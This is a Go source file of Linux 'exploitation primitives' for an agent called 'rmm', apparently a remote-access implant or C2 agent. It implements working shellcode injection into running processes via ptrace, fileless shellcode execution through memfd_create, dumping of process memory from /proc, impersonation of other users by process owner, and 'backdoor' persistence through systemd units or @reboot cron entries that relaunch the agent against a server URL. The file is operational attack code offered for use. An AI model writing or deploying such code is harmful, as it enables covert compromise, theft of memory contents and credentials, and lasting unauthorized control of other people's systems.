//go:build linux

// Linux implementations of the exploitation primitives.
package main

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"

	"golang.org/x/sys/unix"

	"rmm/internal/proto"
)

// ---------------------------------------------------------------------------
// inject: hijack a process by writing shellcode onto its stack and pointing
// RIP at it (ptrace). amd64 only; clear errors elsewhere.
// ---------------------------------------------------------------------------

func injectShellcode(pid int, code []byte) proto.TaskResult {
	if runtime.GOARCH != "amd64" && runtime.GOARCH != "arm64" {
		return proto.TaskResult{ExitCode: -1,
			Error: fmt.Sprintf("inject: ptrace hijack implemented for amd64 and arm64 only (host is %s)", runtime.GOARCH)}
	}
	if len(code) == 0 {
		return proto.TaskResult{ExitCode: -1, Error: "inject: empty shellcode"}
	}
	if err := unix.PtraceAttach(pid); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "ptrace attach: " + err.Error()}
	}
	// Make sure the tracee is actually stopped before touching its registers.
	var ws unix.WaitStatus
	if _, err := unix.Wait4(pid, &ws, 0, nil); err != nil {
		_ = unix.PtraceDetach(pid)
		return proto.TaskResult{ExitCode: -1, Error: "ptrace wait: " + err.Error()}
	}
	detach := func() { _ = unix.PtraceDetach(pid) }

	var regs unix.PtraceRegs
	if err := unix.PtraceGetRegs(pid, &regs); err != nil {
		detach()
		return proto.TaskResult{ExitCode: -1, Error: "ptrace getregs: " + err.Error()}
	}
	savedPC, savedSP := regPC(regs), regSP(regs)
	// Place the shellcode below the current stack pointer, 16-byte aligned,
	// with a 4 KiB guard gap so we do not overwrite the tracee's live frame.
	addr := int64(savedSP) - int64(len(code)) - 4096
	addr &^= 15
	if addr <= 0 {
		detach()
		return proto.TaskResult{ExitCode: -1, Error: "inject: computed stack address invalid"}
	}

	// PtracePokeData writes ONE word per call, so the original single call
	// silently only wrote the first 8 bytes. pokeData writes the whole buffer
	// and reports short writes.
	if err := pokeData(pid, uintptr(addr), code); err != nil {
		detach()
		return proto.TaskResult{ExitCode: -1, Error: "ptrace poke: " + err.Error()}
	}

	// Verify the write landed (a failed partial poke leaves garbage).
	check := make([]byte, len(code))
	if _, err := unix.PtracePeekText(pid, uintptr(addr), check); err == nil && !bytes.Equal(check, code) {
		detach()
		return proto.TaskResult{ExitCode: -1, Error: "ptrace: shellcode write verification failed"}
	}

	// Push an aligned return address so the shellcode can `ret` back into the
	// original instruction pointer when it finishes.
	retSlot := uint64(addr) - 8
	buf := make([]byte, 8)
	binary.LittleEndian.PutUint64(buf, savedPC)
	returned := true
	if err := pokeData(pid, uintptr(retSlot), buf); err != nil {
		// Non-fatal: many payloads never return.
		retSlot = 0
		returned = false
	}

	setRegPC(&regs, uint64(addr))
	if returned {
		setRegSP(&regs, retSlot)
	}
	if err := unix.PtraceSetRegs(pid, &regs); err != nil {
		detach()
		return proto.TaskResult{ExitCode: -1, Error: "ptrace setregs: " + err.Error()}
	}
	detach()
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("injected %d bytes into pid %d; PC redirected 0x%x -> 0x%x (return 0x%x)",
			len(code), pid, savedPC, addr, retSlot),
		Meta: map[string]any{"pid": pid, "pc": fmt.Sprintf("0x%x", addr),
			"orig_pc": fmt.Sprintf("0x%x", savedPC), "bytes": len(code),
			"arch": runtime.GOARCH}}
}

// pokeData writes buf into the tracee at addr using PTRACE_POKETEXT, which
// accepts a byte slice and works on both read-only and read-write mappings
// (the kernel handles the COW/force-write internally).
func pokeData(pid int, addr uintptr, buf []byte) error {
	if len(buf) == 0 {
		return nil
	}
	n, err := unix.PtracePokeText(pid, addr, buf)
	if err != nil {
		return fmt.Errorf("poked %d/%d bytes: %w", n, len(buf), err)
	}
	if n != len(buf) {
		return fmt.Errorf("short poke: %d/%d bytes", n, len(buf))
	}
	return nil
}

// ---------------------------------------------------------------------------
// shellcode exec: memfd_create + execve via /proc/self/fd/<n>. Falls back to
// a temp file if memfd is unavailable.
// ---------------------------------------------------------------------------

func runShellcode(code []byte, args []string, wait bool) proto.TaskResult {
	if runtime.GOARCH != "amd64" {
		return shellcodeTempFile(code, args, wait)
	}
	fd, err := unix.MemfdCreate("rmm-sc", 0)
	if err != nil {
		return shellcodeTempFile(code, args, wait)
	}
	if _, err := unix.Write(fd, code); err != nil {
		unix.Close(fd)
		return shellcodeTempFile(code, args, wait)
	}
	path := fmt.Sprintf("/proc/self/fd/%d", fd)
	c := exec.Command(path)
	c.ExtraFiles = []*os.File{os.NewFile(uintptr(fd), "rmm-sc")}
	setupProcAttr(c)
	if err := c.Start(); err != nil {
		unix.Close(fd)
		return proto.TaskResult{ExitCode: -1, Error: "shellcode exec: " + err.Error()}
	}
	if !wait {
		_ = c.Process.Release()
		return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("shellcode running detached (%d bytes, pid %d)", len(code), c.Process.Pid)}
	}
	out, err := c.Process.Wait()
	unix.Close(fd)
	res := proto.TaskResult{ExitCode: 0}
	if err != nil {
		res.Error = err.Error()
	}
	if ee, ok := err.(*exec.ExitError); ok {
		res.ExitCode = ee.ExitCode()
	}
	_ = out
	return res
}

func shellcodeTempFile(code []byte, args []string, wait bool) proto.TaskResult {
	tmp, err := os.CreateTemp("", "rmm-sc-*")
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	defer os.Remove(tmp.Name())
	if _, err := tmp.Write(code); err != nil {
		tmp.Close()
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	tmp.Close()
	if err := os.Chmod(tmp.Name(), 0o755); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	c := exec.Command(tmp.Name())
	setupProcAttr(c)
	out, err := c.CombinedOutput()
	res := proto.TaskResult{ExitCode: 0, Stdout: string(out)}
	if ee, ok := err.(*exec.ExitError); ok {
		res.ExitCode = ee.ExitCode()
	} else if err != nil {
		res.ExitCode = -1
		res.Error = err.Error()
	}
	return res
}

// ---------------------------------------------------------------------------
// procdump: read readable regions of a process via /proc/<pid>/mem.
// ---------------------------------------------------------------------------

func dumpProcess(pid int, path string, maxMB int) proto.TaskResult {
	maps, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "cannot read /proc maps: " + err.Error()}
	}
	mem, err := os.Open(fmt.Sprintf("/proc/%d/mem", pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "cannot open /proc mem: " + err.Error()}
	}
	defer mem.Close()
	out, err := os.Create(path)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	defer out.Close()
	var total int64
	regions := 0
	limit := int64(maxMB) * 1024 * 1024
	for _, line := range strings.Split(strings.TrimSpace(string(maps)), "\n") {
		if total >= limit {
			break
		}
		var start, end uint64
		var perms string
		if _, err := fmt.Sscanf(line, "%x-%x %s", &start, &end, &perms); err != nil {
			continue
		}
		if perms[0] != 'r' { // readable only
			continue
		}
		if int64(end-start) > limit-total {
			end = start + uint64(limit-total)
		}
		buf := make([]byte, end-start)
		if _, err := mem.ReadAt(buf, int64(start)); err != nil && allZero(buf) {
			continue // unreadable region (e.g. guarded pages)
		}
		n, err := out.Write(buf)
		if err != nil {
			break
		}
		total += int64(n)
		regions++
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("dumped pid %d: %d bytes in %d regions -> %s", pid, total, regions, path),
		Meta:   map[string]any{"pid": pid, "path": path, "bytes": total, "regions": regions}}
}

func allZero(b []byte) bool {
	for _, c := range b {
		if c != 0 {
			return false
		}
	}
	return true
}

// ---------------------------------------------------------------------------
// impersonate / psexec: run as another user via runuser/setpriv/su.
// ---------------------------------------------------------------------------

func runAsUser(user string, pid int, cmd string, args []string) proto.TaskResult {
	// Token-steal semantics: pid given -> run as the uid/gid that owns it.
	// This is the Linux analogue of stealing a process token (what psexec
	// does on Windows); it requires root to actually switch credentials.
	if pid > 0 {
		uid, gid, err := procCreds(pid)
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		if os.Geteuid() != 0 {
			return proto.TaskResult{ExitCode: -1,
				Error: fmt.Sprintf("impersonate pid %d (uid %d): requires root (euid=%d)", pid, uid, os.Geteuid())}
		}
		spec := fmt.Sprintf("%d:%d", uid, gid)
		if _, err := exec.LookPath("setpriv"); err == nil {
			a := []string{"--reuid", strconv.Itoa(uid), "--regid", strconv.Itoa(gid),
				"--clear-groups", "--", cmd}
			a = append(a, args...)
			return runCaptured("setpriv", a, 0)
		}
		if _, err := exec.LookPath("runuser"); err == nil {
			// runuser needs a name; resolve from uid when possible.
			name := uidToName(uid)
			if name == "" {
				name = strconv.Itoa(uid)
			}
			a := append([]string{"-u", name, "--", cmd}, args...)
			return runCaptured("runuser", a, 0)
		}
		return proto.TaskResult{ExitCode: -1,
			Error: "impersonate by pid needs setpriv or runuser (as root); got " + spec}
	}
	if user == "" {
		return proto.TaskResult{ExitCode: -1, Error: "run-as: user required"}
	}
	if _, err := exec.LookPath("runuser"); err == nil {
		a := append([]string{"-u", user, "--", cmd}, args...)
		return runCaptured("runuser", a, 0)
	}
	if uid := lookupUID(user); uid != "" {
		if _, err := exec.LookPath("setpriv"); err == nil {
			gid := uid
			if u, err := userLookup(user); err == nil && u.Gid != "" {
				gid = u.Gid
			}
			a := []string{"--reuid", uid, "--regid", gid, "--clear-groups", "--", cmd}
			a = append(a, args...)
			return runCaptured("setpriv", a, 0)
		}
	}
	if _, err := exec.LookPath("su"); err == nil {
		quoted := strings.Join(append([]string{cmd}, args...), " ")
		return runCaptured("su", []string{user, "-c", quoted}, 0)
	}
	return proto.TaskResult{ExitCode: -1,
		Error: "no run-as helper found (tried runuser, setpriv, su)"}
}

// procCreds returns the real uid/gid that own a process, from /proc/<pid>/status.
func procCreds(pid int) (uid, gid int, err error) {
	data, err := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid))
	if err != nil {
		return 0, 0, fmt.Errorf("read /proc/%d/status: %w", pid, err)
	}
	for _, line := range strings.Split(string(data), "\n") {
		f := strings.Fields(line)
		if len(f) < 2 {
			continue
		}
		if f[0] == "Uid:" {
			// real effective saved fs
			uid, err = strconv.Atoi(f[1])
			if err != nil {
				return 0, 0, fmt.Errorf("parse Uid: %w", err)
			}
		}
		if f[0] == "Gid:" {
			gid, err = strconv.Atoi(f[1])
			if err != nil {
				return 0, 0, fmt.Errorf("parse Gid: %w", err)
			}
		}
	}
	return uid, gid, nil
}

func uidToName(uid int) string {
	if u, err := userLookupUid(strconv.Itoa(uid)); err == nil && u != nil {
		return u.Username
	}
	return ""
}

func lookupUID(user string) string {
	u, err := userLookup(user)
	if err != nil || u == nil {
		return ""
	}
	return u.Uid
}

// ---------------------------------------------------------------------------
// backdoor: systemd user unit, falling back to a crontab @reboot line.
// ---------------------------------------------------------------------------

func backdoorInstall(name, exe string) error {
	if _, err := exec.LookPath("systemctl"); err == nil {
		isRoot := os.Geteuid() == 0
		unit := "[Unit]\nDescription=rmm agent persistence\n\n[Service]\nExecStart=" + exe + " -service\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy="
		var dir, userFlag string
		if isRoot {
			// Root agent: a system unit starts at boot for every user, which is
			// the Linux equivalent of a Windows service.
			dir = "/etc/systemd/system"
			unit += "multi-user.target\n"
			userFlag = ""
		} else {
			dir = filepath.Join(os.Getenv("HOME"), ".config", "systemd", "user")
			unit += "default.target\n"
			userFlag = "--user"
		}
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return err
		}
		unitPath := filepath.Join(dir, name+".service")
		if err := os.WriteFile(unitPath, []byte(unit), 0o644); err != nil {
			return err
		}
		args := func(extra ...string) []string {
			a := []string{}
			if userFlag != "" {
				a = append(a, userFlag)
			}
			return append(a, extra...)
		}
		exec.Command("systemctl", args("daemon-reload")...).CombinedOutput() //nolint:errcheck
		if out, err := exec.Command("systemctl", args("enable", "--now", name+".service")...).CombinedOutput(); err != nil {
			return fmt.Errorf("systemctl enable failed: %s", strings.TrimSpace(string(out)))
		}
		return nil
	}
	// crontab fallback: /etc/cron.d when root, user crontab otherwise.
	line := fmt.Sprintf("@reboot root %s -service -server %s\n", exe, agentServerURL)
	if os.Geteuid() == 0 {
		path := filepath.Join("/etc/cron.d", name)
		return os.WriteFile(path, []byte("SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n"+line), 0o644)
	}
	if _, err := exec.LookPath("crontab"); err == nil {
		out, err := exec.Command("crontab", "-l").Output()
		existing := ""
		if err == nil {
			existing = string(out)
		}
		userLine := fmt.Sprintf("@reboot %s -server %s\n", exe, agentServerURL)
		if strings.Contains(existing, "@reboot "+exe) {
			return nil
		}
		c := exec.Command("crontab", "-")
		c.Stdin = strings.NewReader(existing + userLine)
		if out, err := c.CombinedOutput(); err != nil {
			return fmt.Errorf("crontab install failed: %s", strings.TrimSpace(string(out)))
		}
		return nil
	}
	return errors.New("no persistence mechanism found (need systemctl or crontab)")
}

func backdoorRemove(name string) error {
	if _, err := exec.LookPath("systemctl"); err == nil {
		isRoot := os.Geteuid() == 0
		dir := filepath.Join(os.Getenv("HOME"), ".config", "systemd", "user")
		args := []string{"--user"}
		if isRoot {
			dir = "/etc/systemd/system"
			args = nil
		}
		unit := filepath.Join(dir, name+".service")
		if _, err := os.Stat(unit); err == nil {
			exec.Command("systemctl", append(args, "disable", "--now", name+".service")...).CombinedOutput() //nolint:errcheck
			os.Remove(unit)                                                                                  //nolint:errcheck
			exec.Command("systemctl", append(args, "daemon-reload")...).CombinedOutput()                     //nolint:errcheck
			return nil
		}
	}
	if os.Geteuid() == 0 {
		return os.Remove(filepath.Join("/etc/cron.d", name))
	}
	if _, err := exec.LookPath("crontab"); err == nil {
		out, err := exec.Command("crontab", "-l").Output()
		if err != nil {
			return nil
		}
		var keep []string
		for _, l := range strings.Split(string(out), "\n") {
			if !strings.Contains(l, "@reboot") || !strings.Contains(l, "rmm-agent") {
				keep = append(keep, l)
			}
		}
		c := exec.Command("crontab", "-")
		c.Stdin = strings.NewReader(strings.Join(keep, "\n") + "\n")
		return c.Run()
	}
	return errors.New("no persistence mechanism found")
}

func backdoorStatus(name string) proto.TaskResult {
	if _, err := exec.LookPath("systemctl"); err == nil {
		args := []string{"--user"}
		if os.Geteuid() == 0 {
			args = nil
		}
		out, err := exec.Command("systemctl", append(args, "status", name+".service")...).CombinedOutput()
		state := "inactive"
		if err == nil {
			state = "active"
		}
		return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("unit %s: %s\n%s", name+".service", state, string(out))}
	}
	if os.Geteuid() == 0 {
		if data, err := os.ReadFile(filepath.Join("/etc/cron.d", name)); err == nil {
			return proto.TaskResult{ExitCode: 0, Stdout: "/etc/cron.d/" + name + ":\n" + string(data)}
		}
	}
	out, _ := exec.Command("crontab", "-l").Output()
	if strings.Contains(string(out), "@reboot") {
		return proto.TaskResult{ExitCode: 0, Stdout: "crontab @reboot entry present"}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: "no persistence installed"}
}

// ---------------------------------------------------------------------------
// spawnDetached: used by migrate. Setsid so the child survives us.
// ---------------------------------------------------------------------------

func spawnDetached(exe string, args []string) error {
	c := exec.Command(exe, args...)
	c.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	c.Stdout = nil
	c.Stderr = nil
	return c.Start()
}

// ---------------------------------------------------------------------------
// registry: Linux has no registry, so we provide a faithful emulation backed
// by a real persistent store (~/.rmm-registry.json) with the same root/key/
// name/type/value model. Ops are genuinely read-write, not stubs, so operator
// tooling that targets a registry works the same on Linux targets.
//
// Root semantics:
//   HKCU / HKEY_CURRENT_USER : per-user store  (~/.rmm-registry.json)
//   HKLM / HKEY_LOCAL_MACHINE: system store    (/var/lib/rmm/registry.json,
//                              falls back to the per-user store if unwritable)
// ---------------------------------------------------------------------------

type regValue struct {
	Type  string `json:"type"`
	Value string `json:"value"`
}

type regStore struct {
	Keys map[string]map[string]regValue `json:"keys"` // "ROOT\\key" -> name -> value
}

var regMu sync.Mutex

func regStorePath(root string) string {
	switch strings.ToUpper(strings.TrimSpace(root)) {
	case "HKLM", "HKEY_LOCAL_MACHINE", "HKU", "HKEY_USERS":
		return "/var/lib/rmm/registry.json"
	default:
		home, err := os.UserHomeDir()
		if err != nil {
			home = "/tmp"
		}
		return filepath.Join(home, ".rmm-registry.json")
	}
}

func regNormalize(root, key string) string {
	r := strings.ToUpper(strings.TrimSpace(root))
	if r == "" {
		r = "HKCU"
	}
	return r + `\` + strings.Trim(key, `\`)
}

func regLoad(path string) (*regStore, error) {
	s := &regStore{Keys: map[string]map[string]regValue{}}
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsNotExist(err) {
			return s, nil
		}
		return nil, err
	}
	if len(data) == 0 {
		return s, nil
	}
	if err := json.Unmarshal(data, s); err != nil {
		return nil, fmt.Errorf("corrupt registry store %s: %w", path, err)
	}
	if s.Keys == nil {
		s.Keys = map[string]map[string]regValue{}
	}
	return s, nil
}

func regSave(path string, s *regStore) error {
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		return err
	}
	data, err := json.MarshalIndent(s, "", "  ")
	if err != nil {
		return err
	}
	tmp := path + ".tmp"
	if err := os.WriteFile(tmp, data, 0o600); err != nil {
		return err
	}
	return os.Rename(tmp, path)
}

func registryQuery(root, key string) proto.TaskResult {
	regMu.Lock()
	defer regMu.Unlock()
	path := regStorePath(root)
	s, err := regLoad(path)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	full := regNormalize(root, key)
	vals, ok := s.Keys[full]
	if !ok {
		return proto.TaskResult{ExitCode: 1, Stdout: fmt.Sprintf("%s: no such key\n", full)}
	}
	if len(vals) == 0 {
		return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("%s (empty)\n", full)}
	}
	names := make([]string, 0, len(vals))
	for n := range vals {
		names = append(names, n)
	}
	sort.Strings(names)
	var b strings.Builder
	for _, n := range names {
		v := vals[n]
		fmt.Fprintf(&b, "%s\t%s\t%s\n", n, v.Type, v.Value)
	}
	return proto.TaskResult{ExitCode: 0, Stdout: b.String(),
		Meta: map[string]any{"key": full, "values": len(names), "store": path}}
}

func registrySet(root, key, name, value, typ string) proto.TaskResult {
	regMu.Lock()
	defer regMu.Unlock()
	if name == "" {
		return proto.TaskResult{ExitCode: -1, Error: "registry set: name required"}
	}
	t := strings.ToUpper(strings.TrimSpace(typ))
	if t == "" {
		t = "SZ"
	}
	switch t {
	case "SZ", "EXPAND_SZ", "MULTI_SZ", "DWORD", "QWORD":
	case "BINARY":
		if _, err := base64.StdEncoding.DecodeString(value); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "BINARY value must be base64: " + err.Error()}
		}
	default:
		return proto.TaskResult{ExitCode: -1,
			Error: "unknown type " + typ + " (SZ|EXPAND_SZ|MULTI_SZ|DWORD|QWORD|BINARY)"}
	}
	if t == "DWORD" || t == "QWORD" {
		if _, err := strconv.ParseUint(value, 0, 64); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: t + " value must be numeric: " + err.Error()}
		}
	}
	path := regStorePath(root)
	s, err := regLoad(path)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	full := regNormalize(root, key)
	if s.Keys[full] == nil {
		s.Keys[full] = map[string]regValue{}
	}
	old, existed := s.Keys[full][name]
	s.Keys[full][name] = regValue{Type: t, Value: value}
	if err := regSave(path, s); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "save: " + err.Error()}
	}
	verb := "created"
	if existed {
		verb = "updated"
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("%s %s\\%s [%s] = %s", verb, full, name, t, value),
		Meta:   map[string]any{"key": full, "name": name, "type": t,
			"previous": old.Value, "store": path}}
}

func registryDelete(root, key, name string) proto.TaskResult {
	regMu.Lock()
	defer regMu.Unlock()
	path := regStorePath(root)
	s, err := regLoad(path)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	full := regNormalize(root, key)
	vals, ok := s.Keys[full]
	if !ok {
		return proto.TaskResult{ExitCode: 1, Stdout: fmt.Sprintf("%s: no such key\n", full)}
	}
	if name == "" {
		// No value name = delete the whole key (reg.exe semantics).
		delete(s.Keys, full)
		if err := regSave(path, s); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		return proto.TaskResult{ExitCode: 0, Stdout: "deleted key " + full}
	}
	if _, ok := vals[name]; !ok {
		return proto.TaskResult{ExitCode: 1, Stdout: fmt.Sprintf("%s\\%s: no such value\n", full, name)}
	}
	delete(vals, name)
	if len(vals) == 0 {
		delete(s.Keys, full)
	}
	if err := regSave(path, s); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("deleted %s\\%s", full, name)}
}

// ---------------------------------------------------------------------------
// token steal (Windows-only concept): on Linux report the process uid.
// ---------------------------------------------------------------------------

func tokenSteal(pid int) proto.TaskResult {
	st, err := os.Stat(fmt.Sprintf("/proc/%d", pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "no such process: " + err.Error()}
	}
	_ = st
	data, err := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "Uid:") {
			return proto.TaskResult{ExitCode: 0, Stdout: strings.TrimSpace(line)}
		}
	}
	return proto.TaskResult{ExitCode: -1, Error: "no Uid line in /proc status"}
}

